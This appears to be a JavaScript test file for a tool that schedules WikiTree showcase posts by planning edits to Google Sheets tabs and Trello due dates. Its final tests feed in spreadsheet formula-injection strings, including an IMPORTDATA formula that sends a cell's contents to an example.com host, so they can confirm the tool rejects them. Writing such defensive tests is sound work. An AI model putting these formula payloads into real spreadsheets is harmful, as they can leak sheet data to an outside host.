import test from 'node:test';
import assert from 'node:assert/strict';
import { colLetter, localToUtcIso, planCemetery, planG2gId, planKey, planOns, planOps, planProject, serialOf } from '../js/writeplan.js';
import { G2G_HEADER, G2G_TABS, g2gId } from '../js/g2gid.js';
import { SHEET_TABS } from '../js/sheetlinks.js';

// The zone's offset from UTC in minutes at a moment, the same job Utilities.formatDate does inside Apps Script.
const offsetOf = (zone) => (ms) => {
  const part = new Intl.DateTimeFormat('en-US', { timeZone: zone, timeZoneName: 'longOffset' }).formatToParts(new Date(ms)).find((p) => p.type === 'timeZoneName').value;
  const m = /GMT([+-])(\d\d):(\d\d)/.exec(part);
  return m ? (m[1] === '-' ? -1 : 1) * (Number(m[2]) * 60 + Number(m[3])) : 0;
};
const denver = offsetOf('America/Denver');

test('colLetter and serialOf', () => {
  assert.deepEqual([0, 2, 25, 26, 27].map(colLetter), ['A', 'C', 'Z', 'AA', 'AB']);
  assert.equal(serialOf('2026-12-03'), 46359); // the Post Week of Bloggers in the sheet
  assert.equal(serialOf('2026-12-11'), 46367); // the first Cemetery Showcase Friday in the sheet
  assert.equal(serialOf('2026-12-10'), 46366);
});

test('localToUtcIso: 9 AM Mountain is 16:00 UTC in winter and 15:00 UTC in summer, also across a clock change', () => {
  assert.equal(localToUtcIso('2026-12-09', 9, denver), '2026-12-09T16:00:00.000Z');
  assert.equal(localToUtcIso('2026-07-08', 9, denver), '2026-07-08T15:00:00.000Z');
  assert.equal(localToUtcIso('2027-03-14', 9, denver), '2027-03-14T15:00:00.000Z'); // the Sunday the clocks go forward
  assert.equal(localToUtcIso('2026-11-01', 9, denver), '2026-11-01T16:00:00.000Z'); // the Sunday they go back
});

const onsTable = [['ONS', 'Date of Post', '', 'Link'], ['Canterbury', '2026-11-17'], ['Dew', '2026-12-08'], ['Reilly', '2026-12-15'], ['Van_Orden', '2026-12-22']];

test('planOns: writes the surname (with underscores) into column A of the Tuesday row', () => {
  const plan = planOns({ table: onsTable, iso: '2026-12-08', name: 'Van Orden', profileSurnames: new Set(['dew', 'van orden']) });
  assert.equal(plan.ok, true);
  assert.deepEqual(plan.changes, [{
    type: 'sheet', sheet: 'ONS Showcase', cell: 'A3', label: 'ONS Showcase, Tue 8 Dec 2026: surname', from: 'Dew', to: 'Van_Orden', value: 'Van_Orden',
  }]);
  assert.deepEqual(plan.notes, []);
});

test('planOns: refuses a date that is not a Tuesday, a missing row, and says when nothing changes', () => {
  assert.match(planOns({ table: onsTable, iso: '2026-12-09', name: 'Dew' }).error, /not a Tuesday/);
  assert.match(planOns({ table: onsTable, iso: '2027-06-01', name: 'Dew' }).error, /no row for Tue 1 Jun 2027/);
  assert.match(planOns({ table: [['x', 'y']], iso: '2026-12-08', name: 'Dew' }).error, /column "ONS" was not found/);
  assert.match(planOns({ table: onsTable, iso: '2026-12-08', name: '  ' }).error, /Type the surname/);
  const same = planOns({ table: onsTable, iso: '2026-12-08', name: 'dew' });
  assert.equal(same.ok, true);
  assert.deepEqual(same.changes, []);
});

test('planOns: warns when the surname is not on ONS Profiles', () => {
  const plan = planOns({ table: onsTable, iso: '2026-12-15', name: 'Zzyzx', profileSurnames: new Set(['dew']) });
  assert.equal(plan.changes.length, 1);
  assert.match(plan.notes[0], /Zzyzx is not on the ONS Profiles tab/);
});

const cemTable = [
  ['Post date (Fri)', 'Region (rotation)', 'Cemetery category name', 'Category link', 'Profiles', 'Theme match?', 'Status', 'Notes'],
  ['Fri 12/11/2026', 'North America, Cemeteries', 'Mount Pleasant Cemetery, Toronto, Ontario', 'https://x', '3,167', '', 'Proposed', ''],
  ['Fri 12/18/2026', 'Europe, Cemeteries', 'Belfast City Cemetery, Belfast, Antrim', 'https://y', '2,120', '', 'Proposed', ''],
];

test('planCemetery: writes the name and the count, and leaves the link, Status and Notes alone', () => {
  const plan = planCemetery({ table: cemTable, iso: '2026-12-11', name: 'Fairmount Cemetery, Denver, Colorado', profiles: 1200 });
  assert.equal(plan.ok, true);
  assert.deepEqual(plan.changes.map((c) => [c.cell, c.from, c.to, c.value]), [
    ['C2', 'Mount Pleasant Cemetery, Toronto, Ontario', 'Fairmount Cemetery, Denver, Colorado', 'Fairmount Cemetery, Denver, Colorado'],
    ['E2', '3,167', '1,200', 1200],
  ]);
  assert.ok(plan.changes.every((c) => !/^[DGH]\d/.test(c.cell)));
});

test('planCemetery: an unknown count clears the old one, the same pick changes nothing, and a Thursday is refused', () => {
  const unknown = planCemetery({ table: cemTable, iso: '2026-12-18', name: 'Some Cemetery' });
  assert.deepEqual(unknown.changes.map((c) => [c.cell, c.value]), [['C3', 'Some Cemetery'], ['E3', '']]);
  assert.match(unknown.notes.join(' '), /old count is cleared/);
  const same = planCemetery({ table: cemTable, iso: '2026-12-11', name: 'Mount Pleasant Cemetery, Toronto, Ontario', profiles: '3,167' });
  assert.deepEqual(same.changes, []);
  assert.match(planCemetery({ table: cemTable, iso: '2026-12-10', name: 'X' }).error, /not a Friday/);
  assert.match(planCemetery({ table: cemTable, iso: '2027-01-01', name: 'X' }).error, /no row for/);
});

const projTable = [
  ['Type', 'Project', 'Post Week', 'Image', '', 'Members', 'Year Started'],
  ['Functional', 'Bloggers', '12/3/2026', '', '', '133', '2017'],
  ['Geographic', 'Portugal', '12/10/2026', '', '', '90', '2010'],
  ['Geographic', 'Puritan_Great_Migration', '12/17/2026', '', '', '50', '2010'],
  ['Geographic', 'Ireland', '1/1/2020', '', '', '400', '2009'],
];

test('planProject: the project gets the Thursday as a date serial, found by name whatever the spaces or underscores', () => {
  const plan = planProject({ table: projTable, iso: '2026-12-31', name: 'Puritan Great Migration' });
  assert.equal(plan.ok, true);
  assert.deepEqual(plan.changes, [{
    type: 'sheet', sheet: 'Project Showcase', cell: 'C4', label: 'Project Showcase: Puritan Great Migration, Post Week', from: '12/17/2026', to: '12/31/2026', value: serialOf('2026-12-31'),
  }]);
  assert.match(plan.notes[0], /last featured/);
});

test('planProject: refuses when another project already holds that Thursday, or the project is not listed', () => {
  const clash = planProject({ table: projTable, iso: '2026-12-10', name: 'Ireland' });
  assert.equal(clash.ok, false);
  assert.match(clash.error, /Portugal already has Thu 10 Dec 2026/);
  assert.match(planProject({ table: projTable, iso: '2026-12-31', name: 'Atlantis' }).error, /not on the Project Showcase tab/);
  assert.match(planProject({ table: projTable, iso: '2026-12-30', name: 'Ireland' }).error, /not a Thursday/);
  const same = planProject({ table: projTable, iso: '2026-12-10', name: 'Portugal' });
  assert.deepEqual(same.changes, []);
});

const places = [
  { id: 'c1', name: 'Porto, Norte', status: 'next-up', due: null },
  { id: 'c2', name: 'Perth, Ontario', status: 'next-up', due: '2026-12-09' },
  { id: 'c3', name: 'Dunedin', status: 'done', due: '2026-12-02' },
  { id: 'c4', name: 'Kilmarnock', status: 'next-up', due: '2026-12-16' },
];
const ops = (extra) => planOps({ places, iso: '2026-12-09', name: 'Porto, Norte', offsetMinutesAt: denver, ...extra });

test('planOps: sets the due date to 9 AM Mountain on the Wednesday, and stops when another card already holds it', () => {
  const plan = ops();
  assert.equal(plan.ok, true);
  assert.deepEqual(plan.changes, [{
    type: 'trello', cardId: 'c1', label: 'Trello card "Porto, Norte": due date', from: '(none)', to: 'Wed 9 Dec 2026, 9:00 AM', due: '2026-12-09T16:00:00.000Z',
  }]);
  assert.equal(plan.conflicts.length, 1);
  assert.equal(plan.conflicts[0].replaceable, true);
  assert.match(plan.conflicts[0].message, /Perth, Ontario already has Wed 9 Dec 2026/);
});

test('planOps: replacing clears the other next-up card, never a done card, and unknown cards are refused', () => {
  const plan = ops({ replaceOther: true });
  assert.equal(plan.conflicts.length, 0);
  assert.deepEqual(plan.changes.map((c) => [c.cardId, c.due]), [['c1', '2026-12-09T16:00:00.000Z'], ['c2', null]]);
  const doneClash = planOps({ places, iso: '2026-12-02', name: 'Porto, Norte', offsetMinutesAt: denver });
  assert.match(doneClash.error, /Dunedin was already featured on Wed 2 Dec 2026/);
  assert.match(planOps({ places, iso: '2026-12-23', name: 'Dunedin', offsetMinutesAt: denver }).error, /already been featured/);
  assert.match(planOps({ places, iso: '2026-12-23', name: 'Atlantis', offsetMinutesAt: denver }).error, /no Trello card for Atlantis/);
  assert.match(planOps({ places: [{ id: null, name: 'Porto, Norte', status: 'next-up', due: null }], iso: '2026-12-23', name: 'Porto, Norte', offsetMinutesAt: denver }).error, /no Trello id/);
  assert.match(planOps({ places, iso: '2026-12-10', name: 'Porto, Norte', offsetMinutesAt: denver }).error, /not a Wednesday/);
});

test('planOps: a card that already has the date changes nothing, and a card id wins over the name', () => {
  const same = planOps({ places, iso: '2026-12-16', name: 'Kilmarnock', offsetMinutesAt: denver });
  assert.deepEqual(same.changes, []);
  const byId = planOps({ places, iso: '2026-12-23', name: 'whatever the page typed', cardId: 'c1', offsetMinutesAt: denver });
  assert.equal(byId.changes[0].cardId, 'c1');
});

test('planKey changes when anything about the planned writes changes', () => {
  const a = planKey(ops({ replaceOther: true }).changes);
  assert.equal(a, planKey(ops({ replaceOther: true }).changes));
  assert.notEqual(a, planKey(planOps({ places, iso: '2026-12-23', name: 'Porto, Norte', offsetMinutesAt: denver }).changes));
});

import { planPastWeeks } from '../js/writeplan.js';

test('planCemetery: a cemetery in another region than the week changes that week\'s Region cell, and only that one', () => {
  const plan = planCemetery({ table: cemTable, iso: '2026-12-18', name: 'Pioneer Cemetery, Mason County, West Virginia', profiles: 27, region: 'North America' });
  assert.equal(plan.ok, true);
  assert.deepEqual(plan.changes.map((c) => [c.cell, c.from, c.to, c.value]), [
    ['B3', 'Europe, Cemeteries', 'North America, Cemeteries', 'North America, Cemeteries'],
    ['C3', 'Belfast City Cemetery, Belfast, Antrim', 'Pioneer Cemetery, Mason County, West Virginia', 'Pioneer Cemetery, Mason County, West Virginia'],
    ['E3', '2,120', '27', 27],
  ]);
  assert.match(plan.notes.join(' '), /changes from Europe to North America\. The other weeks keep the rotation/);
});

test('planCemetery: the week\'s own region, "Europe, Cemeteries" spelled out, or no region at all leaves the Region cell alone', () => {
  for (const region of ['Europe', 'europe', 'Europe, Cemeteries']) {
    const plan = planCemetery({ table: cemTable, iso: '2026-12-18', name: 'Some Cemetery', profiles: 5, region });
    assert.ok(plan.changes.every((c) => c.cell !== 'B3'), region);
  }
  const none = planCemetery({ table: cemTable, iso: '2026-12-18', name: 'Some Cemetery', profiles: 5 });
  assert.ok(none.changes.every((c) => c.cell !== 'B3'));
  assert.match(none.notes.join(' '), /No region was given/);
  const missing = planCemetery({ table: [['Post date (Fri)', 'Cemetery category name', 'Profiles'], ['Fri 12/18/2026', 'A', '1']], iso: '2026-12-18', name: 'B', profiles: 2, region: 'Asia' });
  assert.match(missing.notes.join(' '), /Region column was not found/);
});

const pastTable = [
  ['Post date (Fri)', 'Region (rotation)', 'Cemetery category name', 'Category link', 'Profiles', 'Theme match?', 'Status', 'Notes'],
  ['Fri 12/4/2026', 'Asia, Cemeteries', 'A Cemetery', '', '10', '', 'Proposed', ''],
  ['Fri 12/11/2026', 'North America, Cemeteries', 'Mount Pleasant Cemetery, Toronto, Ontario', '', '3,167', '', 'Proposed', ''],
  ['Fri 12/18/2026', 'Europe, Cemeteries', 'Belfast City Cemetery', '', '2,120', '', '', ''],
  ['Fri 12/25/2026', 'Oceania, Cemeteries', 'Westminster Abbey', '', '221', '', 'Proposed', ''],
  ['Fri 11/27/2026', 'Africa, Cemeteries', 'Old One', '', '40', '', 'Posted', ''],
  ['Fri 11/20/2026', 'Africa, Cemeteries', 'Skipped One', '', '40', '', 'Skipped', ''],
  ['Fri 11/13/2026', 'Africa, Cemeteries', '', '', '', '', '', ''],
];

test('planPastWeeks: Fridays before today with a cemetery and Proposed (or no status) become Posted; the rest are left alone', () => {
  const plan = planPastWeeks({ table: pastTable, todayISO: '2026-12-19' });
  assert.equal(plan.ok, true);
  assert.deepEqual(plan.changes.map((c) => [c.cell, c.from, c.to, c.value]), [['G2', 'Proposed', 'Posted', 'Posted'], ['G3', 'Proposed', 'Posted', 'Posted'], ['G4', '', 'Posted', 'Posted']]);
  assert.match(plan.notes.join(' '), /Left as typed: Fri 20 Nov 2026 \(Skipped\)/);
  assert.match(plan.notes.join(' '), /1 past Friday has no cemetery/);
});

test('planPastWeeks: the Friday itself is not past until the next day, and nothing to do is a plain result', () => {
  assert.deepEqual(planPastWeeks({ table: pastTable, todayISO: '2026-12-18' }).changes.map((c) => c.cell), ['G2', 'G3']);
  assert.deepEqual(planPastWeeks({ table: pastTable, todayISO: '2026-12-04' }).changes, []);
  const done = planPastWeeks({ table: pastTable, todayISO: '2026-12-04' });
  assert.equal(done.ok, true);
  assert.match(done.notes[0], /already says Posted/);
  assert.match(planPastWeeks({ table: [['a', 'b']], todayISO: '2026-12-19' }).error, /not found/);
});

// ------------------------------------------------------------------------------------------------------------ G2G post number

test('g2gId: a G2G link (with or without the title), a bare number, or a number a sheet showed with commas; nothing else', () => {
  assert.equal(g2gId('https://www.wikitree.com/g2g/2171234/the-ons-showcase-peasley'), '2171234');
  assert.equal(g2gId('wikitree.com/g2g/2171234'), '2171234');
  assert.equal(g2gId(' 2171234 '), '2171234');
  assert.equal(g2gId(2171234), '2171234');
  assert.equal(g2gId('2,171,234'), '2171234');
  for (const bad of ['', '12', 'abc', 'https://www.wikitree.com/wiki/Space:Peasley_Name_Study', 'https://example.com/g2g/2171234', null, undefined]) assert.equal(g2gId(bad), '', String(bad));
});

test('G2G_TABS names the same tabs and headers as the page reads in sheetlinks.js', () => {
  assert.deepEqual(G2G_TABS, SHEET_TABS);
});

const onsTab = () => [['ONS', 'Date of Post', '', 'Link', 'Links updated'], ['Dew', '20261208', '', '', ''], ['Reilly', '20261215', '', '', '']];

test('planG2gId: the number goes in the row of the date; a tab without the column gets it added at the end', () => {
  const plan = planG2gId({ table: onsTab(), kind: 'ons', iso: '2026-12-08', value: 'https://www.wikitree.com/g2g/2171234/dew' });
  assert.equal(plan.ok, true);
  assert.equal(plan.id, '2171234');
  assert.equal(plan.rowName, 'Dew');
  assert.deepEqual(plan.changes.map((c) => [c.cell, c.value]), [['F1', G2G_HEADER], ['F2', 2171234]]);
  assert.match(plan.notes.join(' '), /no "G2G post" column yet/);
});

test('planG2gId: an existing column is used; the same number changes nothing; a different one is a replaceable conflict', () => {
  const table = onsTab().map((r, i) => [...r, i === 0 ? 'G2G post' : i === 1 ? '2171234' : '']);
  const same = planG2gId({ table, kind: 'ons', iso: '2026-12-08', value: '2171234' });
  assert.deepEqual(same.changes, []);
  assert.match(same.notes.join(' '), /nothing changes/);
  const other = planG2gId({ table, kind: 'ons', iso: '2026-12-08', value: '2199999' });
  assert.equal(other.conflicts.length, 1);
  assert.equal(other.conflicts[0].replaceable, true);
  assert.equal(other.existing, '2171234');
  const replaced = planG2gId({ table, kind: 'ons', iso: '2026-12-08', value: '2199999', replace: true });
  assert.deepEqual(replaced.conflicts, []);
  assert.deepEqual(replaced.changes.map((c) => [c.cell, c.from, c.to]), [['F2', '2171234', '2199999']]);
  const fresh = planG2gId({ table, kind: 'ons', iso: '2026-12-15', value: '2188888' });
  assert.deepEqual(fresh.changes.map((c) => [c.cell, c.from]), [['F3', '(blank)']]);
});

test('planG2gId: a bad number, a wrong weekday, a missing date row, and a missing date column all stop it with a plain reason', () => {
  const t = onsTab();
  assert.match(planG2gId({ table: t, kind: 'ons', iso: '2026-12-08', value: 'soon' }).error, /not a G2G post link or number/);
  assert.match(planG2gId({ table: t, kind: 'ons', iso: '2026-12-09', value: '2171234' }).error, /not a Tuesday/);
  assert.match(planG2gId({ table: t, kind: 'ons', iso: '2026-12-22', value: '2171234' }).error, /no row for/);
  assert.match(planG2gId({ table: [['ONS', 'When']], kind: 'ons', iso: '2026-12-08', value: '2171234' }).error, /"Date of Post" was not found/);
  assert.match(planG2gId({ table: t, kind: 'weddings', iso: '2026-12-08', value: '2171234' }).error, /no G2G post column/);
});

test('planG2gId works for each showcase\'s own date style (OPS yyyymmdd, Projects m/d/yyyy, Cemeteries "Fri m/d/yyyy")', () => {
  const ops = [['Study', 'Date of Post'], ['Porto, Norte', '20261209']];
  assert.equal(planG2gId({ table: ops, kind: 'ops', iso: '2026-12-09', value: '2171234' }).rowName, 'Porto, Norte');
  const psh = [['Type', 'Project', 'Post Week'], ['Functional', 'Bloggers', '12/3/2026']];
  assert.equal(planG2gId({ table: psh, kind: 'projects', iso: '2026-12-03', value: '2171234' }).rowName, 'Bloggers');
  const csh = [['Post date (Fri)', 'Cemetery category name'], ['Fri 12/11/2026', 'Mount Pleasant Cemetery, Toronto, Ontario']];
  assert.equal(planG2gId({ table: csh, kind: 'cemeteries', iso: '2026-12-11', value: '2171234' }).rowName, 'Mount Pleasant Cemetery, Toronto, Ontario');
});

test('planG2gId on the Cemetery Showcase tab also marks the row Posted; a typed status and other tabs are left alone', () => {
  const csh = (status) => [['Post date (Fri)', 'Cemetery category name', 'Status'], ['Fri 12/18/2026', 'Pioneer Cemetery, Mason County, West Virginia', status]];
  const plan = planG2gId({ table: csh('Proposed'), kind: 'cemeteries', iso: '2026-12-18', value: '2171234' });
  assert.equal(plan.statusPosted, true);
  assert.equal(plan.numberChanged, true);
  assert.deepEqual(plan.changes.map((c) => [c.cell, c.from, c.to]), [['D1', '(none)', 'G2G post'], ['D2', '(blank)', '2171234'], ['C2', 'Proposed', 'Posted']]);
  assert.equal(planG2gId({ table: csh(''), kind: 'cemeteries', iso: '2026-12-18', value: '2171234' }).statusPosted, true, 'a blank status becomes Posted');
  assert.equal(planG2gId({ table: csh('Posted'), kind: 'cemeteries', iso: '2026-12-18', value: '2171234' }).statusPosted, false, 'already Posted');
  const skipped = planG2gId({ table: csh('Skipped'), kind: 'cemeteries', iso: '2026-12-18', value: '2171234' });
  assert.equal(skipped.statusPosted, false);
  assert.match(skipped.notes.join(' '), /Skipped.*left as typed/);
  // the same number saved earlier, but the status was never changed: only the status changes
  const table = csh('Proposed').map((r, i) => (i === 0 ? [...r, 'G2G post'] : [...r, 2171234]));
  const again = planG2gId({ table, kind: 'cemeteries', iso: '2026-12-18', value: '2171234' });
  assert.equal(again.numberChanged, false);
  assert.deepEqual(again.changes.map((c) => c.to), ['Posted']);
  // other showcases have no Status column, so nothing about status
  assert.equal(planG2gId({ table: onsTab(), kind: 'ons', iso: '2026-12-08', value: '2171234' }).statusPosted, false);
});

test('a typed name that the sheet would read as a formula is refused', () => {
  const ons = [['ONS', 'Date of Post'], ['', '20261208']];
  const csh = [['Post date (Fri)', 'Cemetery category name', 'Profiles'], ['Fri 12/11/2026', '', '']];
  for (const name of ['=IMPORTXML("x","y")', '+1', '-2', '@x', '  =A1']) {
    assert.match(planOns({ table: ons, iso: '2026-12-08', name }).error, /formula/, name);
    assert.match(planCemetery({ table: csh, iso: '2026-12-11', name }).error, /formula/, name);
  }
  assert.equal(planOns({ table: ons, iso: '2026-12-08', name: "O'Brien-Smith" }).ok, true);
});

test('planCemetery writes only a rotation region, never other text such as a formula', () => {
  const csh = [['Post date (Fri)', 'Region (rotation)', 'Cemetery category name', 'Profiles'], ['Fri 12/11/2026', 'North America, Cemeteries', 'A', '']];
  for (const region of ['=IMPORTDATA("https://example.com/?"&A2)+SUM(0', '+1', 'Atlantis']) {
    const plan = planCemetery({ table: csh, iso: '2026-12-11', name: 'A', region });
    assert.equal(plan.ok, false, region);
    assert.deepEqual(plan.changes, []);
  }
  assert.equal(planCemetery({ table: csh, iso: '2026-12-11', name: 'A', region: 'europe' }).changes[0].value, 'Europe, Cemeteries');
});
